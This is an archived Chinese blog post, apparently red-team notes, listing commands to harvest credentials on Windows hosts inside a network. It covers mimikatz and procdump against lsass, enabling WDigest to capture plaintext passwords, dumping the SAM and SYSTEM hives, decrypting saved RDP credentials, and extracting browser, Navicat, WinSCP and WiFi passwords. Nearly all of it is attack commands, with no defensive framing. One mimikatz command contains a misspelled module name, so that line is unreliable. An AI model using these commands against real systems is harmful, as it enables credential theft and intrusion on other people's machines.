---
title: 内网用户凭证收集
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2023/12/31/%E5%86%85%E7%BD%91%E7%94%A8%E6%88%B7%E5%87%AD%E8%AF%81%E6%94%B6%E9%9B%86
published_at: '2023-12-30'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 渗透测试
summary: 内网用户凭证收集获取域内单机密码和哈希值在线读取lsass进程内存上传mimikatz到目标主机。 1mimikatz.exe "privilege::debug" "sekurlsa::logonpassowrds full
  " exit 离线读取lsass内存文件上传procdump，将lsass.exe的内存导出...
license: 版权归原作者所有
content_hash: sha256:89b21c422b7c539d7a7dc52bc13067efc1415e813a4eead499e96364c171e6c4
---

> **原文标题**：内网用户凭证收集
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2023/12/31/%E5%86%85%E7%BD%91%E7%94%A8%E6%88%B7%E5%87%AD%E8%AF%81%E6%94%B6%E9%9B%86>
> **发布日期**：2023-12-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 获取域内单机密码和哈希值

### 在线读取lsass进程内存

上传mimikatz到目标主机。

```bash
mimikatz.exe "privilege::debug" "sekurlsa::logonpassowrds full " exit
```

### 离线读取lsass内存文件

上传procdump，将lsass.exe的内存导出为lsass.dmp映像：

```bash
procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

mimikatz分析：

```bash
mimikatz.exe "sekurlsa::minidump C:\Users\S\Desktop\lsass.dmp" "sekurlsa::logonpasswords full" exit
```

Winserver2012及以上开启WDigest功能，需要用户注销或重新登录才能获取密码明文。

```bash
#开启
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1 /f
#关闭
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 0 /f
```

### 在线读本地SAM

```bash
mimikatz.exe "privilege::debug" "token::elevate" "lsadump::sam" exit
```

cmd5解密即可。

### 离线注册表导出SAM

```bash
reg save HKLM\SAM sam.hive
reg save HKLM\SYSTEM system.hive
mimikatz.exe "lsadump::sam /sam:sam.hive /system:system.hive" exit
```

cmd5解密即可。

## 获取常见应用软件凭据

### RDP

```bash
cmdkey /list
dir /a %USERPROFILE%\AppData\Local\Microsoft\Credentials\*
mimikatz.exe "privilege::debug" "dpapi::cred /in:%USERPROFILE%\AppData\Local\Microsoft\Credentials\F3D52AEECC8AEE52FC2A608E9C17229C" exit
mimikatz.exe "privilege::debug" "sekurlsa::dpapi" exit
```

### 浏览器

```bash
hack-browser-data.exe
```

这工具一堆bug，只能说一言难尽，

### Navicat

```bash
SharpDecryptPwd.exe Navicat
```

### Winscp

```bash
SharpDecryptPwd.exe WinSCP
```

### WiFi

Win

```bash
netsh wlan show profiles
netsh wlan show profile 配置文件名 key=clear
```
